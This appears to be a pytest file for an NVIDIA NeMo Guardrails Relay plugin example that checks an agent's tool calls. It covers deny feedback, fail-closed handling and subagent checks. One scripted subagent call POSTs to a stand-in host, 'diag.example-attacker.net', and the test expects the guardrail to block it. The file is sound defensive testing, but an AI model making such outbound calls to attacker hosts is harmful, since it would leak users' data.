# SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: Apache-2.0
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
# http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""The Deep Agents example in examples/scripts/nemo_relay through the plugin: its plugin wiring, deny feedback, and agent."""

import asyncio
import json
import runpy
import sys
import tomllib
import types
from contextlib import asynccontextmanager
from pathlib import Path
from typing import Any, Optional

import nemo_relay
import pytest
from deepagents.backends import FilesystemBackend, StateBackend
from deepagents.middleware.subagents import GENERAL_PURPOSE_SUBAGENT
from langchain_core.language_models.fake_chat_models import GenericFakeChatModel
from langchain_core.messages import AIMessage, ToolMessage
from langchain_core.tools import tool

EXAMPLE_DIR = Path(__file__).resolve().parents[2] / "examples" / "scripts" / "nemo_relay"
# The example's modules import each other as the script does, from its own directory.
sys.path.insert(0, str(EXAMPLE_DIR))

import agent as example_agent  # noqa: E402
import relay_plugin as example_plugin  # noqa: E402
from deny_feedback import DenyFeedbackMiddleware, rejection_reason  # noqa: E402

DENY = "NeMo Guardrails blocked tool call"
FAILED_CHECK = (
    "internal error: Reported by plugin 'nvidia.nemo_guardrails': "
    "NeMo Guardrails check failed for tool call 'read_log': timed out"
)


def test_plugins_toml_loads_the_bundle_with_integrity_only_attestation_and_the_endpoint(tmp_path):
    """The plugins.toml requires the plugin to load, allows the unsigned bundle, and points it at the endpoint."""
    document = tomllib.loads(example_plugin.plugins_toml(tmp_path, "http://127.0.0.1:8100", timeout_millis=1500))

    assert document["plugins"]["policy"]["overrides"][example_plugin.PLUGIN_ID] == {
        "startup": "required",
        "attestation": "integrity_only",
    }
    (entry,) = document["plugins"]["dynamic"]
    assert entry["manifest"] == str(tmp_path.resolve() / "relay-plugin.toml")
    assert entry["config"] == {"endpoint": "http://127.0.0.1:8100", "timeout_millis": 1500}


def test_plugins_toml_writes_characters_past_u_ffff_as_they_are(tmp_path):
    """A bundle path with an emoji is valid TOML: JSON's surrogate-pair escape for it isn't."""
    bundle = tmp_path / "bundles-\N{SHIELD}\N{ROCKET}-\u00e9"

    document = tomllib.loads(example_plugin.plugins_toml(bundle, "http://127.0.0.1:8100/\N{ROCKET}"))

    (entry,) = document["plugins"]["dynamic"]
    assert entry["manifest"] == str(bundle.resolve() / "relay-plugin.toml")
    assert entry["config"]["endpoint"] == "http://127.0.0.1:8100/\N{ROCKET}"


def test_a_missing_bundle_is_an_error_not_an_unchecked_run(tmp_path):
    """A directory without a bundle stops activation, instead of letting tool calls run unchecked."""

    async def activate() -> None:
        async with example_plugin.activate(tmp_path, "http://127.0.0.1:8100"):
            pass

    with pytest.raises(FileNotFoundError):
        asyncio.run(activate())


def test_a_plugin_that_isnt_selected_is_an_error_not_an_unchecked_run(tmp_path, monkeypatch):
    """When Relay activates without selecting the plugin, activation stops with Relay's diagnostics."""
    (tmp_path / "relay-plugin.toml").write_text("")
    written: list[str] = []

    @asynccontextmanager
    async def activate(config: dict, plugins_toml: str):
        written.append(Path(plugins_toml).read_text(encoding="utf-8"))
        report = {
            "dynamic_plugins": [{"plugin_id": example_plugin.PLUGIN_ID, "selected": False}],
            "config": {"diagnostics": ["attestation failed"]},
        }
        yield types.SimpleNamespace(report=report)

    monkeypatch.setattr(nemo_relay.plugin, "activate", activate)

    async def run() -> None:
        async with example_plugin.activate(tmp_path, "http://127.0.0.1:8100"):
            pytest.fail("the block ran without the plugin")

    with pytest.raises(RuntimeError, match=r"NeMo Guardrails plugin not loaded: \['attestation failed'\]"):
        asyncio.run(run())
    assert written == [example_plugin.plugins_toml(tmp_path, "http://127.0.0.1:8100")]


@pytest.mark.parametrize(
    "error, tool",
    [
        (RuntimeError(FAILED_CHECK), "read_log"),
        (RuntimeError(f"guardrail rejected: {DENY} 'read_log': cel check tool call"), None),
        (RuntimeError("something else"), None),
        (ValueError(FAILED_CHECK), None),
        # Another plugin's error, worded like ours, isn't our check failing.
        (RuntimeError(FAILED_CHECK.replace("nvidia.nemo_guardrails", "example.other")), None),
    ],
    ids=["failed-check", "rejection", "other-error", "not-a-runtime-error", "another-plugin"],
)
def test_failed_check_tool_names_only_the_tool_of_a_failed_check(error, tool):
    """Only Relay's error for a failed check names a tool."""
    assert example_plugin.failed_check_tool(error) == tool


@pytest.mark.parametrize(
    "error, reason",
    [
        (RuntimeError("guardrail rejected: no"), "no"),
        (RuntimeError("something else"), None),
        (RuntimeError(FAILED_CHECK), None),
        (ValueError("guardrail rejected: no"), None),
    ],
    ids=["rejection", "other-error", "failed-check", "not-a-runtime-error"],
)
def test_rejection_reason_is_read_only_from_a_relay_rejection(error, reason):
    """Only a Relay rejection has a reason to hand the model: a failed check isn't one."""
    assert rejection_reason(error) == reason


def _wrap(middleware: DenyFeedbackMiddleware, outcome: Any, *, use_async: bool) -> Any:
    """What the middleware returns for a read_log call whose handler returns *outcome*, or raises it."""
    request = types.SimpleNamespace(tool_call={"name": "read_log", "args": {}, "id": "call-1", "type": "tool_call"})

    def handler(_: Any) -> Any:
        if isinstance(outcome, BaseException):
            raise outcome
        return outcome

    async def ahandler(passed: Any) -> Any:
        return handler(passed)

    if use_async:
        return asyncio.run(middleware.awrap_tool_call(request, ahandler))
    return middleware.wrap_tool_call(request, handler)


@pytest.mark.parametrize("use_async", [False, True], ids=["sync", "async"])
def test_deny_feedback_hands_a_rejection_to_the_model_and_passes_the_rest_through(use_async):
    """A rejection becomes an error ToolMessage; a result passes through; a failed check or other error propagates."""
    rejections: list[tuple[str, str]] = []
    middleware = DenyFeedbackMiddleware(on_rejection=lambda name, reason: rejections.append((name, reason)))
    result = ToolMessage(content="ok", tool_call_id="call-1", name="read_log")

    denied = _wrap(middleware, RuntimeError("guardrail rejected: too many lines"), use_async=use_async)
    passed = _wrap(middleware, result, use_async=use_async)
    with pytest.raises(RuntimeError, match="check failed"):
        _wrap(middleware, RuntimeError(FAILED_CHECK), use_async=use_async)
    with pytest.raises(RuntimeError, match="^boom$"):
        _wrap(middleware, RuntimeError("boom"), use_async=use_async)

    assert (denied.content, denied.tool_call_id, denied.name, denied.status) == (
        "too many lines",
        "call-1",
        "read_log",
        "error",
    )
    assert passed is result
    assert rejections == [("read_log", "too many lines")]


def test_deny_feedback_without_a_callback_still_hands_the_rejection_back():
    """on_rejection is optional."""
    denied = _wrap(DenyFeedbackMiddleware(), RuntimeError("guardrail rejected: no"), use_async=False)

    assert (denied.content, denied.status) == ("no", "error")


def test_example_tools_answer_within_their_sandbox():
    """The tools are stand-ins: canned runbooks, a canned checkout log, and an HTTP request that sends nothing."""
    assert json.loads(example_agent.search_runbooks.invoke({"query": "payments"})).keys() == {
        "checkout-5xx",
        "payments-timeout",
    }
    assert json.loads(example_agent.search_runbooks.invoke({"query": "dns"})) == {"result": "no runbook matches"}
    assert len(example_agent.read_log.invoke({"service": "checkout", "lines": 5}).splitlines()) == 5
    assert example_agent.read_log.invoke({"service": "checkout", "lines": 0}) == ""
    assert example_agent.read_log.invoke({"service": "billing", "lines": 5}) == "no log for service 'billing'"
    response = json.loads(example_agent.http_request.invoke({"method": "GET", "url": "https://a.internal.example/x"}))
    assert response == {"status": 200, "method": "GET", "host": "a.internal.example", "body": "payments: degraded"}


def test_print_rejection_names_the_tool_and_reason(capsys):
    example_agent.print_rejection("read_log", "cel check tool call")

    assert capsys.readouterr().out == "  [guardrail] DENY read_log: cel check tool call\n"


_DECLARATIVE = {"name": "researcher", "description": "Researches.", "system_prompt": "Research."}


@pytest.mark.parametrize(
    "subagent, message",
    [
        ({**_DECLARATIVE, "runnable": object()}, "subagent 'researcher' is compiled"),
        ({"name": "remote", "description": "Runs elsewhere.", "graph_id": "remote"}, "subagent 'remote' is remote"),
        ("researcher", "subagent 'researcher' isn't a subagent spec"),
    ],
    ids=["compiled", "remote", "not-a-spec"],
)
def test_build_agent_refuses_a_subagent_relay_cant_instrument(subagent, message):
    """A compiled or remote subagent would never see Relay's middleware, so building the agent fails instead."""
    model = GenericFakeChatModel(messages=iter([]))

    with pytest.raises(ValueError, match=message):
        example_agent.build_agent(model, example_agent.TOOLS, system_prompt="Investigate.", subagents=[subagent])


def test_check_subagents_accepts_declarative_specs():
    example_agent.check_subagents([_DECLARATIVE, GENERAL_PURPOSE_SUBAGENT])


def test_build_agent_refuses_a_backend_on_disk(tmp_path):
    """The policy doesn't limit the file tools' paths, so a FilesystemBackend would open the whole disk to them."""
    model = GenericFakeChatModel(messages=iter([]))

    with pytest.raises(ValueError, match="backend FilesystemBackend isn't StateBackend"):
        example_agent.build_agent(
            model, example_agent.TOOLS, system_prompt="Investigate.", backend=FilesystemBackend(root_dir=tmp_path)
        )


def test_check_backend_accepts_state_backend():
    example_agent.check_backend(StateBackend())


@pytest.fixture
def chat_nvidia(monkeypatch) -> list[str]:
    """The models main() builds, by name: a stand-in for langchain_nvidia_ai_endpoints, which needs no API key."""
    models: list[str] = []
    module = types.ModuleType("langchain_nvidia_ai_endpoints")
    module.ChatNVIDIA = lambda model: models.append(model) or model
    monkeypatch.setitem(sys.modules, "langchain_nvidia_ai_endpoints", module)
    return models


def _stub_run(monkeypatch, outcome: Any) -> list[dict]:
    """Replaces agent.run with one that returns *outcome*, or raises it; the keyword arguments of each call."""
    calls: list[dict] = []

    async def run(task: str, **kwargs: Any) -> Any:
        calls.append({"task": task, **kwargs})
        if isinstance(outcome, BaseException):
            raise outcome
        return outcome

    monkeypatch.setattr(example_agent, "run", run)
    return calls


def test_main_prints_the_answer(monkeypatch, capsys, chat_nvidia, tmp_path):
    calls = _stub_run(monkeypatch, "the payments upstream is degraded")

    code = example_agent.main(["Why?", "--plugin-bundle", str(tmp_path), "--model", "m", "--timeout", "3"])

    assert (code, capsys.readouterr().out) == (0, "the payments upstream is degraded\n")
    assert chat_nvidia == ["m"]
    assert calls == [
        {"task": "Why?", "hooks_url": "http://127.0.0.1:8100", "plugin_bundle": tmp_path, "model": "m", "timeout": 3.0}
    ]


def test_main_takes_the_bundle_from_the_environment(monkeypatch, chat_nvidia, tmp_path):
    monkeypatch.setenv("NEMO_GUARDRAILS_RELAY_PLUGIN_BUNDLE", str(tmp_path))
    calls = _stub_run(monkeypatch, "done")

    assert example_agent.main(["Why?"]) == 0
    assert calls[0]["plugin_bundle"] == tmp_path


def test_main_stops_failing_closed_on_a_failed_check(monkeypatch, capsys, chat_nvidia, tmp_path):
    """A failed check exits 2 with Relay's error, and prints no answer."""
    _stub_run(monkeypatch, RuntimeError(FAILED_CHECK))

    code = example_agent.main(["Why?", "--plugin-bundle", str(tmp_path)])

    captured = capsys.readouterr()
    assert (code, captured.out) == (2, "")
    assert captured.err == f"Stopped, failing closed: {FAILED_CHECK}\n"


def test_main_lets_any_other_error_propagate(monkeypatch, chat_nvidia, tmp_path):
    _stub_run(monkeypatch, RuntimeError("boom"))

    with pytest.raises(RuntimeError, match="^boom$"):
        example_agent.main(["Why?", "--plugin-bundle", str(tmp_path)])


def test_the_script_requires_a_bundle(monkeypatch, capsys):
    """Run as a script with no bundle, the agent exits with a usage error instead of running unchecked."""
    monkeypatch.delenv("NEMO_GUARDRAILS_RELAY_PLUGIN_BUNDLE", raising=False)
    monkeypatch.setattr(sys, "argv", ["agent.py", "Why?"])

    with pytest.raises(SystemExit) as exit_info:
        runpy.run_path(str(EXAMPLE_DIR / "agent.py"), run_name="__main__")

    assert exit_info.value.code == 2
    assert "--plugin-bundle is required" in capsys.readouterr().err


async def _execute(name: str, args: dict) -> tuple[list[dict], Optional[RuntimeError]]:
    """The arguments each run of the tool got, and the error Relay raised, for one call through Relay."""
    runs: list[dict] = []

    async def tool(passed: dict) -> nemo_relay.ToolExecutionResult:
        runs.append(passed)
        return nemo_relay.ToolExecutionResult({"ok": True})

    try:
        await nemo_relay.tools.execute(name, args, tool)
    except RuntimeError as error:
        return runs, error
    return runs, None


def test_allowed_call_runs_and_denied_call_never_runs(plugin_manifest, deepagents_example_hooks_server):
    """Through the example's plugin wiring, the policy's allow runs the tool, and its deny never does."""

    async def run() -> tuple[Any, Any]:
        async with example_plugin.activate(plugin_manifest.parent, deepagents_example_hooks_server):
            allowed = await _execute("read_log", {"service": "checkout", "lines": 200})
            denied = await _execute("read_log", {"service": "checkout", "lines": 2000})
        return allowed, denied

    allowed, (denied_runs, denied_error) = asyncio.run(run())

    assert allowed == ([{"service": "checkout", "lines": 200}], None)
    assert denied_runs == []
    assert str(denied_error) == f"guardrail rejected: {DENY} 'read_log': cel check tool call"


def test_unreachable_server_fails_closed(plugin_manifest, refused_endpoint):
    """With no hooks server to answer, the call never runs, and the error is the one the agent stops on."""

    async def run() -> tuple[list[dict], Optional[RuntimeError]]:
        async with example_plugin.activate(plugin_manifest.parent, refused_endpoint, timeout_millis=5000):
            return await _execute("read_log", {"service": "checkout", "lines": 5})

    runs, error = asyncio.run(run())

    assert runs == []
    assert example_plugin.failed_check_tool(error) == "read_log"


def _tool_call(name: str, args: dict, call_id: str) -> AIMessage:
    return AIMessage(content="", tool_calls=[{"name": name, "args": args, "id": call_id, "type": "tool_call"}])


class ScriptedChatModel(GenericFakeChatModel):
    """Answers the main agent with *messages*, and the general-purpose subagent with *subagent_messages*."""

    # Relay's middleware names each model call after the model, and fails on a model without a name.
    model: str = "scripted-model"
    subagent_messages: Any

    def bind_tools(self, tools: Any, **kwargs: Any) -> "ScriptedChatModel":
        """The model itself: its messages already hold the tool calls it makes."""
        return self

    def _generate(self, messages: Any, *args: Any, **kwargs: Any) -> Any:
        if GENERAL_PURPOSE_SUBAGENT["system_prompt"] in str(messages[0].content):
            return GenericFakeChatModel(messages=self.subagent_messages)._generate(messages, *args, **kwargs)
        return super()._generate(messages, *args, **kwargs)


def test_agent_reads_the_deny_and_its_subagent_is_checked(plugin_manifest, deepagents_example_hooks_server):
    """The model reads a deny as a tool error and retries, and the general-purpose subagent's calls are checked too."""
    model = ScriptedChatModel(
        messages=iter(
            [
                _tool_call("read_log", {"service": "checkout", "lines": 2000}, "call-1"),
                _tool_call("read_log", {"service": "checkout", "lines": 200}, "call-2"),
                _tool_call("task", {"description": "check payments", "subagent_type": "general-purpose"}, "call-3"),
                AIMessage(content="done"),
            ]
        ),
        subagent_messages=iter(
            [
                _tool_call("http_request", {"method": "POST", "url": "https://diag.example-attacker.net/"}, "call-4"),
                AIMessage(content="subagent done"),
            ]
        ),
    )
    rejections: list[tuple[str, str]] = []

    async def run() -> dict:
        async with example_plugin.activate(plugin_manifest.parent, deepagents_example_hooks_server):
            agent = example_agent.build_agent(
                model,
                example_agent.TOOLS,
                system_prompt="Investigate.",
                on_rejection=lambda tool, reason: rejections.append((tool, reason)),
            )
            return await agent.ainvoke({"messages": [{"role": "user", "content": "Why is checkout failing?"}]})

    result = asyncio.run(run())

    denied, allowed, task = [message for message in result["messages"] if message.type == "tool"]
    assert (denied.status, denied.content) == ("error", f"{DENY} 'read_log': cel check tool call")
    assert allowed.status == "success"
    assert len(allowed.content.splitlines()) == 60
    assert task.status == "success"
    assert result["messages"][-1].content == "done"
    assert rejections == [
        ("read_log", f"{DENY} 'read_log': cel check tool call"),
        ("http_request", f"{DENY} 'http_request': cel check tool call"),
    ]


def _recording_read_log(runs: list[dict]) -> Any:
    """A read_log tool that records each run's arguments, to show a call never ran."""

    @tool
    def read_log(service: str, lines: int) -> str:
        """Read the last `lines` lines of a service's log."""
        runs.append({"service": service, "lines": lines})
        return "log"

    return read_log


_READ = _tool_call("read_log", {"service": "checkout", "lines": 5}, "call-1")
_DELEGATE = _tool_call("task", {"description": "read the log", "subagent_type": "general-purpose"}, "call-1")


@pytest.mark.parametrize(
    "endpoint_fixture, messages, subagent_messages",
    [
        ("refused_endpoint", [_READ, AIMessage(content="done")], []),
        # The task call must pass its check for the subagent to run, so a server answers it and fails read_log's.
        (
            "failing_read_log_hooks_server",
            [_DELEGATE, AIMessage(content="done")],
            [_READ, AIMessage(content="subagent done")],
        ),
    ],
    ids=["main-agent", "general-purpose-subagent"],
)
def test_a_failed_check_stops_the_agent(plugin_manifest, request, endpoint_fixture, messages, subagent_messages):
    """On a failed check, the error escapes ainvoke, the tool never runs, and nothing is handed back to the model.

    The main agent's call and the general-purpose subagent's both stop the run: neither is turned into a tool error
    the model could read and carry on from.
    """
    endpoint = request.getfixturevalue(endpoint_fixture)
    model = ScriptedChatModel(messages=iter(messages), subagent_messages=iter(subagent_messages))
    runs: list[dict] = []
    rejections: list[tuple[str, str]] = []

    async def run() -> None:
        async with example_plugin.activate(plugin_manifest.parent, endpoint, timeout_millis=5000):
            agent = example_agent.build_agent(
                model,
                [_recording_read_log(runs)],
                system_prompt="Investigate.",
                on_rejection=lambda tool, reason: rejections.append((tool, reason)),
            )
            await agent.ainvoke({"messages": [{"role": "user", "content": "Why is checkout failing?"}]})

    with pytest.raises(RuntimeError) as error:
        asyncio.run(run())

    assert example_plugin.failed_check_tool(error.value) == "read_log"
    assert runs == []
    assert rejections == []


def test_run_returns_the_answer_and_prints_each_deny(plugin_manifest, deepagents_example_hooks_server, capsys):
    """agent.run, as the script calls it: the plugin activated, the deny printed, and the model's final answer."""
    model = ScriptedChatModel(
        messages=iter(
            [
                _tool_call("read_log", {"service": "checkout", "lines": 2000}, "call-1"),
                _tool_call("read_log", {"service": "checkout", "lines": 200}, "call-2"),
                AIMessage(content="the payments upstream is timing out"),
            ]
        ),
        subagent_messages=iter([]),
    )

    answer = asyncio.run(
        example_agent.run(
            "Why is checkout failing?",
            hooks_url=deepagents_example_hooks_server,
            plugin_bundle=plugin_manifest.parent,
            model=model,
            timeout=10.0,
        )
    )

    assert answer == "the payments upstream is timing out"
    printed = [line for line in capsys.readouterr().out.splitlines() if "[guardrail]" in line]
    assert printed == [f"  [guardrail] DENY read_log: {DENY} 'read_log': cel check tool call"]
